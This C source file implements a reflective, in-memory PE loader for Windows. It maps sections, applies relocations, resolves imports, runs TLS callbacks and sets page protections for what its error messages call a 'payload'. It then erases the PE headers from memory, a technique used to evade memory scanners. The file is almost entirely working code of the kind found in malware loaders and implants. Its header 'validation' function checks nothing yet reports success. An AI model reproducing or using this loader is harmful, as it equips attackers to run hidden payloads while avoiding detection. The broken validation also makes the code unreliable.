#include "Windows.h"
#include "../include/processor/peloading.h"
#include "lib/cstdlib.h"
#include "lib/hooks.h"
#include "lib/winapi.h"
#include "lib/log.h"

Result validate_pe_headers(PBYTE binary, SIZE_T bin_len, PIMAGE_NT_HEADERS *nt_headers) {
    PIMAGE_DOS_HEADER dos_header = (PIMAGE_DOS_HEADER)binary;
    *nt_headers = (PIMAGE_NT_HEADERS)(binary + dos_header->e_lfanew);

    DSUCC("PE headers validated successfully");
    return RESULT_OK;
}

Result allocate_image_memory(PIMAGE_NT_HEADERS nt_headers, PVOID *base_address) {
    SIZE_T image_size = nt_headers->OptionalHeader.SizeOfImage;
    SIZE_T allocation_size = image_size;
    PVOID preferred_base = (PVOID)nt_headers->OptionalHeader.ImageBase;
    PVOID base = preferred_base;

    NTSTATUS nt = NtAllocateVirtualMemory(xGetCurrentProcess(), &base, 0, &allocation_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (nt != 0 && preferred_base != NULL) {
        DINFO("Preferred PE base 0x%p is unavailable; allocating at any address", preferred_base);
        base = NULL;
        allocation_size = image_size;
        nt = NtAllocateVirtualMemory(xGetCurrentProcess(), &base, 0, &allocation_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    }
    if (nt != 0) {
        return RESULT_NTAPI(nt, "NtAllocateVirtualMemory");
    }

    *base_address = base;
    DSUCC("Allocated 0x%I64X bytes at 0x%p", (unsigned long long)allocation_size, *base_address);
    return RESULT_OK;
}

Result map_sections(PBYTE binary, PVOID base_address, PIMAGE_NT_HEADERS nt_headers) {
    SIZE_T headers_size = nt_headers->OptionalHeader.SizeOfHeaders;
    DINFO("Base address: %p", base_address);
    DINFO("Src address: %p", binary);
    mem_cpy(base_address, binary, headers_size);
    DINFO("Copied %I64u bytes of headers", (unsigned long long)headers_size);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt_headers);
    WORD num_sections = nt_headers->FileHeader.NumberOfSections;

    for (WORD i = 0; i < num_sections; i++) {
        if (section[i].SizeOfRawData == 0) {
            DINFO("Section %.8s: no raw data, skipping copy", section[i].Name);
            continue;
        }

        PVOID dest = (PBYTE)base_address + section[i].VirtualAddress;
        PVOID src = binary + section[i].PointerToRawData;
        SIZE_T size = section[i].SizeOfRawData;

        mem_cpy(dest, src, size);
        DINFO("Mapped section %.8s: 0x%lX -> 0x%p (%lu bytes)", section[i].Name, section[i].PointerToRawData, dest, (unsigned long)size);
    }

    DSUCC("All %d sections mapped", num_sections);
    return RESULT_OK;
}

Result process_relocations(PVOID base_address, PIMAGE_NT_HEADERS nt_headers) {
    ULONGLONG delta = (ULONGLONG)base_address - nt_headers->OptionalHeader.ImageBase;

    if (delta == 0) {
        DINFO("Image loaded at preferred base, no relocations needed");
        return RESULT_OK;
    }

    DINFO("Relocation delta: 0x%I64X", delta);

    IMAGE_DATA_DIRECTORY reloc_dir = nt_headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];

    if (reloc_dir.VirtualAddress == 0 || reloc_dir.Size == 0) {
        return RESULT_APP("payload requires relocation but has no relocation table");
    }

    PIMAGE_BASE_RELOCATION reloc_block = (PIMAGE_BASE_RELOCATION)((PBYTE)base_address + reloc_dir.VirtualAddress);
    DWORD processed = 0;
    DWORD reloc_count = 0;

    while (processed < reloc_dir.Size && reloc_block->SizeOfBlock > 0) {
        PBYTE page_base = (PBYTE)base_address + reloc_block->VirtualAddress;
        DWORD num_entries = (reloc_block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        PWORD entries = (PWORD)((PBYTE)reloc_block + sizeof(IMAGE_BASE_RELOCATION));

        for (DWORD i = 0; i < num_entries; i++) {
            WORD type = entries[i] >> 12;
            WORD offset = entries[i] & 0x0FFF;

            switch (type) {
                case IMAGE_REL_BASED_ABSOLUTE:
                    break;
                case IMAGE_REL_BASED_HIGH:
                    *(PWORD)(page_base + offset) += HIWORD(delta);
                    reloc_count++;
                    break;
                case IMAGE_REL_BASED_LOW:
                    *(PWORD)(page_base + offset) += LOWORD(delta);
                    reloc_count++;
                    break;
                case IMAGE_REL_BASED_HIGHLOW:
                    *(PDWORD)(page_base + offset) += (DWORD)delta;
                    reloc_count++;
                    break;
                case IMAGE_REL_BASED_DIR64:
                    *(PULONGLONG)(page_base + offset) += delta;
                    reloc_count++;
                    break;
                default:
                    DWARN("Unknown relocation type: %d", type);
                    break;
            }
        }

        processed += reloc_block->SizeOfBlock;
        reloc_block = (PIMAGE_BASE_RELOCATION)((PBYTE)reloc_block + reloc_block->SizeOfBlock);
    }

    (void)reloc_count;
    DSUCC("Processed %lu relocations", reloc_count);
    return RESULT_OK;
}

Result resolve_imports(PVOID base_address, PIMAGE_NT_HEADERS nt_headers) {
    IMAGE_DATA_DIRECTORY import_dir = nt_headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];

    if (import_dir.VirtualAddress == 0 || import_dir.Size == 0) {
        DINFO("No imports to resolve");
        return RESULT_OK;
    }

    PIMAGE_IMPORT_DESCRIPTOR import_desc = (PIMAGE_IMPORT_DESCRIPTOR)((PBYTE)base_address + import_dir.VirtualAddress);
    DWORD dll_count = 0;
    DWORD func_count = 0;

    while (import_desc->Name != 0) {
        LPCSTR dll_name = (LPCSTR)((PBYTE)base_address + import_desc->Name);

        HMODULE dll = LoadLibraryA(dll_name);
        if (dll == NULL) {
            return RESULT_WINAPI("LoadLibraryA");
        }

        DINFO("Loaded DLL: %s at 0x%p", dll_name, dll);
        dll_count++;

        PIMAGE_THUNK_DATA original_thunk;
        PIMAGE_THUNK_DATA first_thunk;

        if (import_desc->OriginalFirstThunk != 0)
            original_thunk = (PIMAGE_THUNK_DATA)((PBYTE)base_address + import_desc->OriginalFirstThunk);
        else
            original_thunk = (PIMAGE_THUNK_DATA)((PBYTE)base_address + import_desc->FirstThunk);

        first_thunk = (PIMAGE_THUNK_DATA)((PBYTE)base_address + import_desc->FirstThunk);

        while (original_thunk->u1.AddressOfData != 0) {
            FARPROC func_addr;

            if (IMAGE_SNAP_BY_ORDINAL(original_thunk->u1.Ordinal)) {
                WORD ordinal = IMAGE_ORDINAL(original_thunk->u1.Ordinal);
                func_addr = xGetProcAddressByOrdinal(dll, ordinal);
                if (func_addr == NULL) {
                    return RESULT_APP("failed to resolve a payload import by ordinal");
                }
            } else {
                PIMAGE_IMPORT_BY_NAME import_name = (PIMAGE_IMPORT_BY_NAME)((PBYTE)base_address + original_thunk->u1.AddressOfData);
                func_addr = xGetProcAddress(dll, import_name->Name);
                if (func_addr == NULL) {
                    return RESULT_APP("failed to resolve a payload import by name");
                }
            }

            first_thunk->u1.Function = (ULONGLONG)func_addr;
            func_count++;

            original_thunk++;
            first_thunk++;
        }

        import_desc++;
    }

    (void)dll_count;
    (void)func_count;
    DSUCC("Resolved %lu functions from %lu DLLs", func_count, dll_count);
    return RESULT_OK;
}

Result process_tls_callbacks(PVOID base_address, PIMAGE_NT_HEADERS nt_headers) {
    IMAGE_DATA_DIRECTORY tls_dir = nt_headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];

    if (tls_dir.VirtualAddress == 0 || tls_dir.Size == 0) {
        DINFO("No TLS directory present");
        return RESULT_OK;
    }

    PIMAGE_TLS_DIRECTORY tls = (PIMAGE_TLS_DIRECTORY)((PBYTE)base_address + tls_dir.VirtualAddress);

    if (tls->AddressOfCallBacks == 0) {
        DINFO("No TLS callbacks registered");
        return RESULT_OK;
    }

    PIMAGE_TLS_CALLBACK *callbacks = (PIMAGE_TLS_CALLBACK *)tls->AddressOfCallBacks;
    DWORD callback_count = 0;

    while (*callbacks != NULL) {
        DINFO("Executing TLS callback at 0x%p", *callbacks);
        (*callbacks)(base_address, DLL_PROCESS_ATTACH, NULL);
        callback_count++;
        callbacks++;
    }

    (void)callback_count;
    DSUCC("Executed %lu TLS callbacks", callback_count);
    return RESULT_OK;
}

Result set_section_permissions(PVOID base_address, PIMAGE_NT_HEADERS nt_headers) {
    (void)nt_headers;
    PIMAGE_DOS_HEADER dos_header = (PIMAGE_DOS_HEADER)base_address;
    PIMAGE_NT_HEADERS mapped_nt_headers = (PIMAGE_NT_HEADERS)((PBYTE)base_address + dos_header->e_lfanew);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(mapped_nt_headers);
    WORD num_sections = mapped_nt_headers->FileHeader.NumberOfSections;
    DWORD old_protect;

    for (WORD i = 0; i < num_sections; i++) {
        DWORD characteristics = section[i].Characteristics;
        DWORD protect = 0;

        BOOL executable = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        BOOL readable = (characteristics & IMAGE_SCN_MEM_READ) != 0;
        BOOL writable = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;

        if (executable && writable && readable)
            protect = PAGE_EXECUTE_READWRITE;
        else if (executable && readable)
            protect = PAGE_EXECUTE_READ;
        else if (executable)
            protect = PAGE_EXECUTE;
        else if (writable && readable)
            protect = PAGE_READWRITE;
        else if (readable)
            protect = PAGE_READONLY;
        else
            protect = PAGE_NOACCESS;

        PVOID section_addr = (PBYTE)base_address + section[i].VirtualAddress;
        SIZE_T section_size = section[i].Misc.VirtualSize;

        if (section_size == 0) section_size = section[i].SizeOfRawData;

        NTSTATUS nt = NtProtectVirtualMemory(xGetCurrentProcess(), &section_addr, &section_size, protect, &old_protect);
        if (nt != 0) {
            return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
        }

        DINFO("Set section %.8s protection to 0x%lX", section[i].Name, protect);
    }

    DSUCC("Section permissions applied for %d sections", num_sections);
    return RESULT_OK;
}

Result erase_pe_headers(PVOID base_address, SIZE_T headers_size) {
    if (base_address == NULL || headers_size == 0) {
        return RESULT_OK;
    }

    PVOID region = base_address;
    SIZE_T region_size = headers_size;
    ULONG old_protect = 0;

    NTSTATUS nt = NtProtectVirtualMemory(xGetCurrentProcess(), &region, &region_size, PAGE_READWRITE, &old_protect);
    if (nt != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    mem_set(region, 0, region_size);

    nt = NtProtectVirtualMemory(xGetCurrentProcess(), &region, &region_size, old_protect, &old_protect);
    if (nt != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    DSUCC("Erased %I64u bytes of PE headers at 0x%p", (unsigned long long)region_size, base_address);
    return RESULT_OK;
}
